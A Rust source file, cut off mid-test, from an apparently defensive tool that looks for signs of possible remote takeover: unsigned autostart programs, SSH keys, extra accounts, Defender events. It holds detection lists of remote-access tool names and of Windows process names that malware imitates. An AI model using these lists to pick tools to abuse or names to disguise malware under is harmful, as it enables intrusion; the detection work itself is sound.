//! Signs that something could take control of this computer. They are facts and never a verdict: a
//! program that lets a friend help you looks the same as one that somebody put there to watch you. And
//! this is no virus scanner, so without any sign there can still be something.
use crate::changes::{Snapshot, now_ms};
use crate::commands::{Runs, in_file, stem, what_a_shell_runs, what_runs};
use crate::held;
use crate::listing::Listing;
use crate::places::{APP, Places, path_key};
use crate::secrets::hide;
use crate::snapshot::{list_files, modified_ms};
use crate::ssh;
use crate::system::{ItemKind, Protection, Signature, System, SystemItem, UNKNOWN};
use crate::system::{accounts::ADMINISTRATOR, has_whole_path, is_in_windows_folder, still_so};
use rayon::prelude::*;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::cmp::Reverse;
use std::collections::{BTreeSet, HashMap, HashSet};
use std::fmt::Write;
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

/// Those that matter most come first.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum Kind {
    /// What you trust was changed while something else was installed. So nothing is left out then.
    TrustChanged,
    /// Microsoft Defender has found something.
    Harmful,
    /// It says that it has removed or blocked it. Who knows what else came along.
    Stopped,
    DefenderOff,
    /// Microsoft Defender was told not to look there.
    LeftOut,
    /// Made to see and use a computer from somewhere else.
    RemoteControl,
    /// Starts by itself, and gets what it runs from the internet or has it scrambled.
    Hidden,
    /// Named like a part of Windows, but it isn't one.
    Disguised,
    /// Starts by itself, and this computer doesn't accept its signature.
    Doubtful,
    /// Starts by itself, and nobody has signed it.
    Unsigned,
    /// Someone else can sign in.
    Account,
    /// Whoever has the other half of this key can sign in from somewhere else.
    Key,
    /// Starts by itself, and is a script without a signature. Hardly any has one, so this is no sign that
    /// something could take control. It is only good to know.
    Script,
}

#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub struct Sign {
    pub kind: Kind,
    /// What people would call it.
    pub name: String,
    /// A file in most cases. For a hidden one it is the command, and for an account what it may do.
    pub place: String,
    /// Who has signed the file.
    pub signer: Option<String>,
    /// Tells another file or command with the same name from this one, if there is no signer to do so.
    /// For what Microsoft Defender says, it is the time.
    pub mark: Option<String>,
}

/// Something that starts without anyone asking for it.
#[derive(Debug)]
pub struct Start {
    pub item: SystemItem,
    pub runs: Runs,
    pub signature: Signature,
}

/// A look at the whole computer.
pub struct Look {
    pub signs: Vec<Sign>,
    /// The same before several files of one program became one sign.
    pub all: Vec<Sign>,
    pub starts: Vec<Start>,
    /// What we couldn't look at.
    pub unread: BTreeSet<ItemKind>,
    /// A file with keys that we couldn't read.
    pub closed: Vec<PathBuf>,
    /// Whether we could read what Microsoft Defender has found. Always true on other systems.
    pub knows_defender: bool,
    /// Whether we could read what the scheduled tasks run.
    pub knows_tasks: bool,
    /// Folders and files that we couldn't open, and disks that would have taken too long.
    pub unreadable: usize,
    pub too_slow: Vec<PathBuf>,
    /// Without admin rights, there are things that a system doesn't even tell us about.
    pub is_admin: bool,
}

impl Look {
    /// How many start by themselves without us knowing what that is, or who has signed it.
    pub fn unclear(&self) -> usize {
        self.starts
            .iter()
            .filter(|start| start.is_unclear())
            .count()
    }

    /// Whether we could look at all kinds of things. Some files that can't be opened are normal.
    pub fn is_whole(&self) -> bool {
        self.unread.is_empty() && self.knows_defender && self.knows_tasks
    }
}

impl Start {
    pub fn is_unclear(&self) -> bool {
        match self.runs {
            Runs::Unknown => true,
            // Only Windows has signatures that we can look at.
            Runs::File(_) => cfg!(windows) && self.signature == Signature::Unknown,
            Runs::Missing(_) | Runs::Hidden(_) => false,
        }
    }
}

/// What Microsoft Defender said longer ago isn't news.
const A_MONTH_MS: i64 = 30 * 24 * 60 * 60 * 1000;

/// `is_known` says which signs you trust. They come back in the second list.
pub fn check(
    places: &Places,
    system: &dyn System,
    is_known: &dyn Fn(&Sign) -> bool,
) -> anyhow::Result<(Look, Vec<Sign>)> {
    let ((state, tasks), files) = rayon::join(
        || rayon::join(|| system.read(), || system.commands_of_tasks()),
        || list_files(places),
    );
    let (state, limit) = (state?, Limit::default());
    let knows_tasks = tasks.is_some();
    // Without that, all of them are unclear.
    let mut commands = tasks.unwrap_or_default();
    commands.extend(system.commands_of_services(&state));
    let starts = look_into(system.starts(&state, &commands), system, &limit, &|_| true);
    let mut signs: Vec<Sign> = starts
        .iter()
        .filter_map(|start| sign_of(start, &limit))
        .collect();
    let stand_out = files
        .entries
        .par_iter()
        .filter(|(path, _)| stands_out(path));
    let stand_out: Vec<&PathBuf> = stand_out.map(|(path, _)| path).collect();
    signs.extend(signs_in(&stand_out, system, &limit));
    signs.extend(state.items.iter().filter_map(installed));
    let you = system.you();
    // Elsewhere, `Root` is somebody else than `root`.
    let is_same = |you: &String, name: &str| match cfg!(windows) {
        true => you.eq_ignore_ascii_case(name),
        false => you == name,
    };
    let is_you = |item: &&SystemItem| you.iter().any(|you| is_same(you, &item.id));
    let accounts = state
        .items
        .iter()
        .filter(|item| item.kind == ItemKind::Account);
    signs.extend(accounts.filter(|item| !is_you(item)).map(can_sign_in));
    let (keys, closed) = ssh::keys_to_sign_in(places);
    signs.extend(keys.into_iter().map(|(file, line)| Sign {
        kind: Kind::Key,
        mark: Some(mark_of(line.as_bytes())),
        name: line,
        place: file.to_string_lossy().into_owned(),
        signer: None,
    }));
    let events = system.protection(A_MONTH_MS);
    let knows_defender = events.is_some();
    let events = still_so(events.unwrap_or_default());
    signs.extend(events.into_iter().filter_map(from_defender));
    // Before several signs become one, or what you trust could stand in front of something else.
    let (known, all): (Vec<Sign>, _) = signs.into_iter().partition(|sign| is_known(sign));
    let look = Look {
        signs: tidy(Vec::clone(&all)),
        all,
        starts,
        unread: state.unread,
        closed,
        knows_defender,
        knows_tasks,
        unreadable: files.unreadable.len(),
        too_slow: files.too_slow,
        is_admin: system.is_admin(),
    };
    Ok((look, tidy(known)))
}

/// What wasn't there before an install.
pub struct New {
    pub signs: Vec<Sign>,
    /// Names of what starts by itself since then, if we couldn't tell what it runs or who has signed that.
    pub unclear: Vec<String>,
}

/// The signs that weren't there before an install. New keys for SSH have their own place in a receipt.
pub fn since(before: &Snapshot, after: &Snapshot, started_ms: i64, system: &dyn System) -> New {
    let mut skip = &before.system.unread | &after.system.unread;
    if before.admin != after.admin {
        // Windows shows some tasks to administrators only.
        skip.insert(ItemKind::ScheduledTask);
    }
    let changed = match before.files.entries.is_empty() {
        // If only the settings were looked at, all files would be new.
        true => HashSet::new(),
        false => {
            let (_, changed) = Listing::compare(&before.files.entries, &after.files.entries);
            let changed = changed.into_iter();
            changed.map(|(path, ..)| path_key(path)).collect()
        }
    };
    let limit = Limit::default();
    let news = News {
        shots: [before, after],
        changed,
        known: before
            .system
            .items
            .iter()
            .map(|item| ((item.kind, item.id.as_str()), item.value.as_str()))
            .collect(),
        system,
    };
    let is_new = |item: &SystemItem| !skip.contains(&item.kind) && news.is_new(item);
    let new_items = || after.system.items.iter().filter(|item| is_new(item));
    let new: HashSet<(ItemKind, &str)> = new_items()
        .map(|item| (item.kind, item.id.as_str()))
        .collect();
    let starts = system.starts(&after.system, &after.tasks).into_iter();
    // What is in the startup folder of Windows is only a file, and not in the list of the system.
    let is_file = |item: &SystemItem| {
        cfg!(windows) && item.kind == ItemKind::Startup && has_whole_path(&item.id)
    };
    let starts = starts.filter(|item| is_file(item) || !skip.contains(&item.kind));
    let (new, old): (Vec<_>, Vec<_>) = starts.partition(|item| match is_file(item) {
        true => news.is_new_file(Path::new(&item.id)),
        false => new.contains(&(item.kind, item.id.as_str())),
    });
    let mut starts = look_into(new, system, &limit, &|_| true);
    // What starts by itself for a long time can have got another program.
    let is_other = |runs: &Runs| matches!(runs, Runs::File(file) if news.is_new_file(file));
    starts.extend(look_into(old, system, &limit, &is_other));
    let mut signs = Vec::new();
    let mut unclear = BTreeSet::new();
    for start in &starts {
        match sign_of(start, &limit) {
            Some(sign) => signs.push(sign),
            None if start.is_unclear() => drop(unclear.insert(hide(short_name(&start.item)))),
            None => {}
        }
    }
    let files = after.files.entries.par_iter().map(|(path, _)| path);
    let files = files.filter(|path| stands_out(path) && news.is_new_file(path));
    signs.extend(signs_in(&files.collect::<Vec<_>>(), system, &limit));
    signs.extend(new_items().filter_map(installed));
    let accounts = new_items().filter(|item| item.kind == ItemKind::Account);
    signs.extend(accounts.map(can_sign_in));
    let events = system.protection(now_ms() - started_ms);
    if events.is_none() {
        eprintln!("{APP}: couldn't find out whether Microsoft Defender has found something");
    }
    signs.extend(events.into_iter().flatten().filter_map(from_defender));
    New {
        signs: tidy(signs),
        unclear: unclear.into_iter().collect(),
    }
}

struct News<'a> {
    /// The computer before and after.
    shots: [&'a Snapshot; 2],
    /// Files that are new or not the same any more.
    changed: HashSet<String>,
    /// What the first look knows about each item.
    known: HashMap<(ItemKind, &'a str), &'a str>,
    system: &'a dyn System,
}

impl News<'_> {
    fn is_new(&self, item: &SystemItem) -> bool {
        let [before, after] = self.shots;
        // Older versions didn't write that down.
        let [old, new] = [before, after].map(|shot| shot.tasks.get(&item.id));
        let is_unknown = [old, new]
            .iter()
            .any(|commands| commands.is_none_or(|commands| commands.contains(UNKNOWN)));
        let runs_other = !is_unknown && old != new;
        match self.known.get(&(item.kind, item.id.as_str())) {
            None => before.system.looked_for(item),
            Some(_) if runs_other => true,
            // It is all in a file then.
            Some(value) if value.is_empty() && item.value.is_empty() => {
                let files = files_of(item, self.system);
                files.iter().any(|file| self.is_new_file(file))
            }
            Some(value) => ![*value, &item.value].contains(&UNKNOWN) && *value != item.value,
        }
    }

    /// Also if it has another size or date now.
    fn is_new_file(&self, path: &Path) -> bool {
        self.changed.contains(&path_key(path))
    }
}

/// One sign for each thing, those that matter most first.
pub fn tidy(mut signs: Vec<Sign>) -> Vec<Sign> {
    signs.sort();
    let mut seen: BTreeSet<[Option<String>; 4]> = BTreeSet::new();
    let mut tools: BTreeSet<String> = BTreeSet::new();
    // A program is often installed, in a folder with several files, and starts by itself as well.
    let has_file = |sign: &Sign| sign.signer.is_some() || sign.mark.is_some();
    let last_find = |sign: &Sign| sign.is_found_file().then(|| Reverse(sign.mark.clone()));
    signs.sort_by_key(|sign| (sign.kind, !has_file(sign), last_find(sign)));
    signs.retain(|sign| {
        let name = format!("{:?} {}", sign.kind, sign.name);
        let place = Path::new(&sign.place);
        let is_tool = sign.kind == Kind::RemoteControl;
        let is_first = is_tool && tools.insert(sign.name.clone());
        // Files in one folder only belong together if the same people have signed them.
        let place = match is_tool && sign.signer.is_some() {
            true => place.parent().map(path_key),
            false => Some(path_key(place)),
        };
        let mark = sign.mark.clone().filter(|_| !sign.is_found_file());
        seen.insert([Some(name), place, sign.signer.clone(), mark])
            && (!is_tool || is_first || has_file(sign))
    });
    signs
}

/// Reading what others have put there must not take forever.
#[derive(Default)]
struct Limit {
    read: AtomicU64,
}

impl Limit {
    const OF_ONE: u64 = 1 << 30;
    const OF_ALL: u64 = 4 << 30;

    /// Whether there is time for one more file.
    fn has_time_for(&self, length: u64) -> bool {
        length <= Limit::OF_ONE
            && self.read.fetch_add(length, Ordering::Relaxed) + length <= Limit::OF_ALL
    }

    fn signature(&self, file: &Path, system: &dyn System) -> Signature {
        let length = fs::metadata(file).map_or(0, |data| data.len());
        match self.has_time_for(length) {
            true => system.signature(file),
            false => Signature::Unknown,
        }
    }

    /// Tells this file from another one in the same place. An app of macOS is a folder, and what runs is
    /// in it.
    fn mark(&self, path: &Path) -> Option<String> {
        const MOST_FILES: usize = 100;
        if !path.is_dir() {
            return self.mark_of_file(path);
        }
        let files = fs::read_dir(path.join("Contents/MacOS")).ok()?;
        let files = files.map(|file| Some(file.ok()?.path()));
        let mut files: Vec<PathBuf> = files.take(MOST_FILES).collect::<Option<_>>()?;
        files.sort();
        let marks: Option<Vec<String>> = files.iter().map(|file| self.mark_of_file(file)).collect();
        marks.map(|marks| mark_of(marks.concat().as_bytes()))
    }

    fn mark_of_file(&self, path: &Path) -> Option<String> {
        let mut file = held::open_plain(path).ok()?;
        let data = file.metadata().ok()?;
        if !self.has_time_for(data.len()) {
            return Some(format!("{} {}", data.len(), modified_ms(&data)));
        }
        let (mut all, mut part) = (Sha256::new(), vec![0; 1 << 16]);
        loop {
            match file.read(&mut part).ok()? {
                0 => return Some(in_letters(&all.finalize())),
                length => all.update(&part[..length]),
            }
        }
    }
}

/// Only those of which `is_wanted` says so.
fn look_into(
    items: Vec<SystemItem>,
    system: &dyn System,
    limit: &Limit,
    is_wanted: &(dyn Fn(&Runs) -> bool + Sync),
) -> Vec<Start> {
    // Each command is one of its own.
    let all = items.into_par_iter().flat_map_iter(|item| {
        let all = what_starts(&item, system).into_iter();
        let all = all.filter(|runs| is_wanted(runs));
        all.map(move |runs| (item.clone(), runs))
    });
    let (items, runs): (Vec<SystemItem>, Vec<Runs>) = all.unzip();
    let files: BTreeSet<&PathBuf> = runs
        .iter()
        .filter_map(|runs| match runs {
            Runs::File(file) => Some(file),
            _ => None,
        })
        .collect();
    let signed = files
        .into_par_iter()
        .map(|file| (file.clone(), limit.signature(file, system)));
    let signed: HashMap<PathBuf, Signature> = signed.collect();
    let start = |(item, runs): (SystemItem, Runs)| {
        let signature = match &runs {
            Runs::File(file) => signed[file].clone(),
            _ => Signature::Unknown,
        };
        Start {
            item,
            runs,
            signature,
        }
    };
    items.into_iter().zip(runs).map(start).collect()
}

fn signs_in(files: &[&PathBuf], system: &dyn System, limit: &Limit) -> Vec<Sign> {
    let signs = files
        .par_iter()
        .filter_map(|file| about(file, &limit.signature(file, system), None, limit));
    signs.collect()
}

fn sign_of(start: &Start, limit: &Limit) -> Option<Sign> {
    let name = short_name(&start.item);
    match &start.runs {
        Runs::File(file) => about(file, &start.signature, Some(name), limit),
        Runs::Hidden(command) => Some(Sign {
            kind: Kind::Hidden,
            name: hide(name),
            place: hide(command).chars().take(MOST_SHOWN).collect(),
            signer: None,
            mark: Some(mark_of(command.as_bytes())),
        }),
        Runs::Missing(_) => None,
        Runs::Unknown => Some(Sign {
            kind: Kind::RemoteControl,
            name: remote_tool(name)?.into(),
            place: String::new(),
            signer: None,
            mark: None,
        }),
    }
}

/// `starts_as` is there if it starts by itself.
fn about(
    file: &Path,
    signature: &Signature,
    starts_as: Option<&str>,
    limit: &Limit,
) -> Option<Sign> {
    let name = file.file_name()?.to_string_lossy();
    let signer = match signature {
        Signature::By(name) => Some(name.clone()),
        _ => None,
    };
    // Someone could have given it another name.
    let names = [Some(&*name), starts_as, signer.as_deref()];
    let tool = names.into_iter().flatten().find_map(remote_tool);
    let (kind, name) = if let Some(tool) = tool {
        (Kind::RemoteControl, tool.into())
    } else if is_disguised(file, signature) {
        (Kind::Disguised, name.into_owned())
    } else if starts_as.is_some() && *signature == Signature::Nobody {
        let kind = if is_script(file) {
            Kind::Script
        } else {
            Kind::Unsigned
        };
        (kind, name.into_owned())
    } else if starts_as.is_some() && *signature == Signature::Doubtful {
        (Kind::Doubtful, name.into_owned())
    } else {
        return None;
    };
    Some(Sign {
        kind,
        name,
        place: file.to_string_lossy().into_owned(),
        mark: if signer.is_none() {
            limit.mark(file)
        } else {
            None
        },
        signer,
    })
}

fn installed(item: &SystemItem) -> Option<Sign> {
    let (name, folder) = match item.kind {
        ItemKind::InstalledProgram => (item.program_name(), item.program_folder()),
        ItemKind::Package => (item.id.split_once(':')?.1, None),
        _ => return None,
    };
    let folder = folder.unwrap_or_default().trim().trim_matches('"');
    Some(Sign {
        kind: Kind::RemoteControl,
        name: remote_tool(name)?.into(),
        place: folder.into(),
        signer: None,
        mark: None,
    })
}

fn can_sign_in(account: &SystemItem) -> Sign {
    Sign {
        kind: Kind::Account,
        name: account.id.clone(),
        place: account.value.clone(),
        signer: None,
        mark: None,
    }
}

/// What you trust isn't what it was before an install.
pub fn trust_changed() -> Sign {
    Sign {
        kind: Kind::TrustChanged,
        name: String::new(),
        place: String::new(),
        signer: None,
        mark: None,
    }
}

fn from_defender(event: Protection) -> Option<Sign> {
    let (kind, name, place, when) = match event {
        Protection::Found {
            name,
            place,
            stopped,
            when,
        } => match stopped {
            true => (Kind::Stopped, name, place, Some(when)),
            false => (Kind::Harmful, name, place, Some(when)),
        },
        Protection::LeavesOut(place) => (Kind::LeftOut, String::new(), place, None),
        Protection::TurnedOff(when) => {
            (Kind::DefenderOff, String::new(), String::new(), Some(when))
        }
        Protection::TurnedOn | Protection::LooksAt(_) => return None,
    };
    Some(Sign {
        kind,
        name,
        place,
        signer: None,
        mark: when,
    })
}

/// What people write themselves. Not those that are made so that nobody can read them, such as `.vbe`.
fn is_script(file: &Path) -> bool {
    const ENDINGS: &[&str] = &[
        "ahk", "au3", "bat", "cjs", "cmd", "js", "lua", "mjs", "php", "pl", "ps1", "py", "pyw",
        "rb", "sh", "ts", "vbs", "wsf",
    ];
    file.extension()
        .is_some_and(|end| ENDINGS.iter().any(|one| end.eq_ignore_ascii_case(one)))
}

impl Sign {
    pub fn could_take_control(&self) -> bool {
        self.kind != Kind::Script
    }

    pub fn is_admin(&self) -> bool {
        self.kind == Kind::Account && self.place == ADMINISTRATOR
    }

    /// Whether this is about exactly the same thing.
    pub fn is_same(&self, other: &Sign) -> bool {
        let key = |sign: &Sign| path_key(Path::new(&sign.place));
        self.kind == other.kind
            && self.name == other.name
            && key(self) == key(other)
            && self.signer == other.signer
            && (self.mark == other.mark || self.is_found_file() && self.mark > other.mark)
    }

    /// Whether Microsoft Defender means a file. It can find the same one again and again, and then only the
    /// last time counts. Each command is one of its own.
    fn is_found_file(&self) -> bool {
        [Kind::Harmful, Kind::Stopped].contains(&self.kind) && has_whole_path(&self.place)
    }
}

/// What people can find it by.
pub fn short_name(item: &SystemItem) -> &str {
    if item.is_of_cron() {
        return &item.id;
    }
    let name = item.id.strip_prefix("user:").unwrap_or(&item.id);
    let name = name.rsplit(['/', '\\']).next().unwrap_or(name);
    let mut ends = [".plist", ".service", ".lnk"].iter();
    ends.find_map(|end| name.strip_suffix(end)).unwrap_or(name)
}

pub fn mark_of(bytes: &[u8]) -> String {
    in_letters(&Sha256::digest(bytes))
}

fn in_letters(bytes: &[u8]) -> String {
    bytes.iter().fold(String::new(), |mut text, byte| {
        let _ = write!(text, "{byte:02x}");
        text
    })
}

/// Programs that are made to see and use a computer from somewhere else, and how their files, services
/// and signers begin. Only what has no other use: thieves like to install these, because no virus
/// scanner minds them.
const REMOTE_TOOLS: &[(&str, &[&str])] = &[
    ("Action1", &["action1"]),
    ("Ammyy Admin", &["ammyy"]),
    ("AnyDesk", &["anydesk"]),
    ("Atera", &["atera"]),
    ("BeyondTrust Remote Support", &["bomgar"]),
    (
        "Chrome Remote Desktop",
        &["chromeremotedesktop", "chromoting", "remotinghost"],
    ),
    ("DWService", &["dwagent", "dwagsvc", "dwservice"]),
    ("FleetDeck", &["fleetdeck"]),
    (
        "GoTo Resolve",
        &["gotoassist", "gotoresolve", "logmeinresolve"],
    ),
    ("HopToDesk", &["hoptodesk"]),
    ("ISL Online", &["islalwayson", "isllight", "islonline"]),
    (
        "LogMeIn",
        &[
            "lmirescue",
            "logmeinclient",
            "logmeinguardian",
            "logmeinrescue",
        ],
    ),
    ("MeshCentral", &["meshagent", "meshcentral"]),
    ("NetSupport Manager", &["netsupport"]),
    ("NinjaOne", &["ninjaone", "ninjarmm"]),
    ("Pulseway", &["pulseway"]),
    ("Radmin", &["radmin", "rserver3"]),
    ("RemotePC", &["remotepc"]),
    ("Remote Utilities", &["remoteutilities", "rutserv"]),
    ("RustDesk", &["rustdesk"]),
    ("ScreenConnect", &["connectwise", "screenconnect"]),
    ("SimpleHelp", &["simplehelp"]),
    ("Splashtop", &["splashtop"]),
    ("Supremo", &["supremo"]),
    ("Syncro", &["syncrolive", "syncromsp", "syncroservice"]),
    ("Tactical RMM", &["tacticalrmm"]),
    ("TeamViewer", &["teamviewer"]),
    ("UltraViewer", &["ultraviewer"]),
    (
        "VNC",
        &[
            "realvnc",
            "tightvnc",
            "tigervncs",
            "tvnserver",
            "ultravnc",
            "vncserver",
            "winvnc",
            "x0vnc",
            "x11vnc",
        ],
    ),
    ("xrdp", &["xrdp"]),
    ("Zoho Assist", &["zohoassist"]),
];

pub fn remote_tool(name: &str) -> Option<&'static str> {
    // `com.demo.AnyDesk.Helper` has it in the middle.
    let parts = std::iter::once(name).chain(name.split('.'));
    let plain = |part: &str| -> String {
        let letters = part.chars().filter(|c| c.is_alphanumeric());
        letters.flat_map(char::to_lowercase).collect()
    };
    let is_it = |part: &str| {
        let mut tools = REMOTE_TOOLS.iter();
        // `Radmin VPN` and `RealVNC Viewer` let nobody in, and `SimpleHelper` isn't SimpleHelp.
        let is_other = |rest: &str| {
            rest.starts_with("er") || ["viewer", "vpn"].iter().any(|end| rest.contains(end))
        };
        let is_one = |start: &&str| {
            let rest = part.strip_prefix(*start);
            rest.is_some_and(|rest| !is_other(rest))
        };
        let found = tools.find(|(_, starts)| starts.iter().any(&is_one));
        found.map(|(name, _)| *name)
    };
    parts.map(plain).find_map(|part| is_it(&part))
}

/// Programs that only Windows has. Each is in its folder, and Microsoft has signed it.
const PARTS_OF_WINDOWS: &[&str] = &[
    "applicationframehost",
    "audiodg",
    "backgroundtaskhost",
    "conhost",
    "csrss",
    "ctfmon",
    "dllhost",
    "dwm",
    "explorer",
    "fontdrvhost",
    "logonui",
    "lsass",
    "msmpeng",
    "rundll32",
    "runtimebroker",
    "searchhost",
    "searchindexer",
    "securityhealthservice",
    "securityhealthsystray",
    "services",
    "shellexperiencehost",
    "sihost",
    "smartscreen",
    "smss",
    "spoolsv",
    "startmenuexperiencehost",
    "svchost",
    "taskhostw",
    "taskmgr",
    "textinputhost",
    "userinit",
    "wininit",
    "winlogon",
    "wmiprvse",
    "wudfhost",
];

fn is_named_like_windows(file: &Path) -> bool {
    let has_ending = file
        .extension()
        .is_some_and(|end| end.eq_ignore_ascii_case("exe"));
    has_ending && PARTS_OF_WINDOWS.contains(&stem(file).as_str())
}

fn is_disguised(file: &Path, signature: &Signature) -> bool {
    let is_from_microsoft = match signature {
        Signature::By(name) => name.starts_with("Microsoft "),
        Signature::Nobody | Signature::Doubtful => false,
        Signature::Unknown => return false,
    };
    !is_from_microsoft
        && is_named_like_windows(file)
        && !is_in_windows_folder(&file.to_string_lossy())
}

/// Whether the name alone is a reason to look closer. This is asked for every file.
fn stands_out(file: &Path) -> bool {
    let Some(ending) = file.extension() else {
        return false;
    };
    let is_program = ["app", "exe"]
        .iter()
        .any(|end| ending.eq_ignore_ascii_case(end));
    is_program
        && (is_named_like_windows(file)
            || remote_tool(&file.file_name().unwrap_or_default().to_string_lossy()).is_some())
}

/// More than this of a command isn't kept.
const MOST_SHOWN: usize = 1000;

/// One for each command, and at least one, unless it is turned off.
fn what_starts(item: &SystemItem, system: &dyn System) -> Vec<Runs> {
    if item.value == UNKNOWN {
        return vec![Runs::Unknown];
    }
    if !item.value.is_empty() {
        return match item.is_of_cron() {
            true => what_a_shell_runs(&item.value),
            false => what_runs(&item.value),
        };
    }
    let files = files_of(item, system);
    let is_off = |file: &PathBuf| fs::read_link(file).is_ok_and(|to| to == Path::new("/dev/null"));
    if files.iter().any(is_off) {
        return Vec::new();
    }
    let mut all: Vec<Runs> = files.iter().flat_map(|file| in_file(file)).collect();
    if all.is_empty() {
        all.push(Runs::Unknown);
    }
    all
}

/// The files for launchd or systemd that say what this runs.
fn files_of(item: &SystemItem, system: &dyn System) -> Vec<PathBuf> {
    match item.kind {
        ItemKind::Startup => vec![PathBuf::from(&item.id)],
        ItemKind::Service => system.package_files(item),
        _ => Vec::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::system::accounts::account;
    use crate::system::windows_folder;
    use crate::test_pc::Pc;

    fn item(kind: ItemKind, id: &str, value: &str) -> SystemItem {
        SystemItem {
            kind,
            id: id.into(),
            value: value.into(),
        }
    }

    impl Pc {
        fn add(&self, new: SystemItem) {
            let mut state = self.system.read().unwrap();
            state
                .items
                .retain(|item| (item.kind, &item.id) != (new.kind, &new.id));
            state.items.insert(new);
            self.system.write(&state).unwrap();
        }

        /// A program that starts when you sign in, and who has signed it.
        fn starts(&self, name: &str, file: &str, by: Option<&str>) {
            self.write(file, "a program");
            let path = self.path(file);
            self.system.sign(&path, by).unwrap();
            let command = format!("\"{}\" --quiet", path.display());
            self.add(item(ItemKind::Startup, name, &command));
        }

        fn look(&self) -> Look {
            check(&self.places, &self.system, &|_| false).unwrap().0
        }

        fn found(&self) -> Vec<(Kind, String)> {
            kinds(self.look().signs)
        }
    }

    fn kinds(signs: Vec<Sign>) -> Vec<(Kind, String)> {
        let signs = signs.into_iter();
        signs.map(|sign| (sign.kind, sign.name)).collect()
    }

    #[test]
    fn a_script_without_a_signature_is_only_a_script() {
        let pc = Pc::new();
        pc.starts("Backup", "home/.x/backup.cmd", None);
        pc.starts("Keys", "home/.x/keys.AHK", None);
        assert_eq!(
            pc.found(),
            [
                (Kind::Script, "backup.cmd".into()),
                (Kind::Script, "keys.AHK".into())
            ]
        );
        assert!(!pc.look().signs.iter().any(Sign::could_take_control));
        // This one is made so that nobody can read it.
        pc.starts("Odd", "home/.x/odd.vbe", None);
        let found = pc.look().signs.into_iter().filter(Sign::could_take_control);
        assert_eq!(kinds(found.collect()), [(Kind::Unsigned, "odd.vbe".into())]);
    }

    #[test]
    fn only_what_nobody_signed_is_a_sign() {
        let pc = Pc::new();
        assert_eq!(pc.found(), []);
        pc.starts("Good", "home/.good/good.exe", Some("Good Inc."));
        assert_eq!(pc.found(), []);
        pc.starts("Demo", "home/.demo/demo.exe", None);
        assert_eq!(pc.found(), [(Kind::Unsigned, "demo.exe".into())]);
        let look = pc.look();
        let sign = &look.signs[0];
        assert_eq!(Path::new(&sign.place), pc.path("home/.demo/demo.exe"));
        assert_eq!((&sign.signer, look.starts.len()), (&None, 2));
        // It is known again, until it is another file.
        assert!(sign.is_same(&pc.look().signs[0]));
        pc.write("home/.demo/demo.exe", "b program");
        assert!(!sign.is_same(&pc.look().signs[0]));
    }

    #[test]
    fn what_is_not_there_any_more_is_no_sign() {
        let pc = Pc::new();
        let gone = pc.path("home/.gone/gone.exe").display().to_string();
        pc.add(item(ItemKind::Startup, "Gone", &gone));
        let look = pc.look();
        assert_eq!(look.signs, []);
        assert_eq!(look.starts[0].runs, Runs::Missing(gone.into()));
    }

    #[test]
    fn a_program_to_control_a_computer_is_named_once() {
        let pc = Pc::new();
        let folder = "programs/AnyDesk";
        let file = format!("{folder}/AnyDesk.exe");
        pc.starts("AnyDesk", &file, Some("AnyDesk Software GmbH"));
        pc.write(&format!("{folder}/AnyDesk_service.exe"), "x");
        let service = pc.path(&format!("{folder}/AnyDesk_service.exe"));
        let by = Some("AnyDesk Software GmbH");
        pc.system.sign(&service, by).unwrap();
        let id = r"HKLM\Software\X\AnyDesk";
        pc.add(item(ItemKind::InstalledProgram, id, "AnyDesk"));
        pc.add(item(ItemKind::Package, "apt:anydesk", ""));
        assert_eq!(pc.found(), [(Kind::RemoteControl, "AnyDesk".into())]);
        // A second one in another place is somebody else's.
        pc.write("home/AppData/Local/x/anydesk.exe", "x");
        assert_eq!(pc.found().len(), 2);
    }

    /// The name of the file is easy to change, and the signature isn't.
    #[test]
    fn a_renamed_program_to_control_a_computer_is_found_too() {
        let pc = Pc::new();
        pc.starts("Update", "home/.x/update.exe", Some("ConnectWise, LLC"));
        assert_eq!(pc.found(), [(Kind::RemoteControl, "ScreenConnect".into())]);
    }

    #[test]
    fn knows_programs_to_control_a_computer_by_all_their_names() {
        for (name, tool) in [
            ("AnyDesk.exe", Some("AnyDesk")),
            ("com.philandro.anydesk.Helper", Some("AnyDesk")),
            ("ScreenConnect.ClientService.exe", Some("ScreenConnect")),
            ("ScreenConnect Client (0123abcd)", Some("ScreenConnect")),
            ("TeamViewer_Service.exe", Some("TeamViewer")),
            ("rustdesk", Some("RustDesk")),
            ("tvnserver.exe", Some("VNC")),
            ("Splashtop Streamer", Some("Splashtop")),
            ("tigervnc-standalone-server", Some("VNC")),
            ("RealVNC Server", Some("VNC")),
            ("Radmin Server 3.5", Some("Radmin")),
            // These only look at another computer, or have nothing to do with it.
            ("SimpleHelp Remote Access", Some("SimpleHelp")),
            ("SimpleHelper.exe", None),
            ("RealVNC Viewer 7", None),
            ("tigervnc-viewer", None),
            ("tigervnc-common", None),
            ("tiger-vnc", None),
            ("Radmin Viewer 3.5", None),
            ("Radmin VPN 1.4", None),
            ("vncviewer.exe", None),
            ("Discord.exe", None),
            ("Syncrosoft License Control", None),
            ("LogMeIn Hamachi", None),
            ("", None),
        ] {
            assert_eq!(remote_tool(name), tool, "{name}");
        }
    }

    #[test]
    fn a_program_that_is_named_like_a_part_of_windows_is_found_anywhere() {
        let pc = Pc::new();
        let name = "programs/Windows/Microsoft/RuntimeBroker.exe";
        let file = pc.path(name);
        pc.write(name, "x");
        // Without signatures there is no telling.
        assert_eq!(pc.found(), []);
        pc.system.sign(&file, Some("Microsoft Windows")).unwrap();
        assert_eq!(pc.found(), []);
        let disguised = [(Kind::Disguised, "RuntimeBroker.exe".to_string())];
        for other in [None, Some("Demo Ltd.")] {
            pc.system.sign(&file, other).unwrap();
            assert_eq!(pc.found(), disguised);
        }
        let real = Path::new(&windows_folder()).join(r"System32\svchost.exe");
        assert!(!cfg!(windows) || !is_disguised(&real, &Signature::Nobody));
    }

    #[test]
    fn what_we_cannot_judge_is_counted() {
        let pc = Pc::new();
        pc.starts("Good", "home/.good/good.exe", Some("Good Inc."));
        assert_eq!(pc.look().unclear(), 0);
        pc.add(item(ItemKind::Service, "closed", UNKNOWN));
        pc.add(item(ItemKind::Service, "far", r"\\server\share\x.exe"));
        // Nobody could tell what the tasks run.
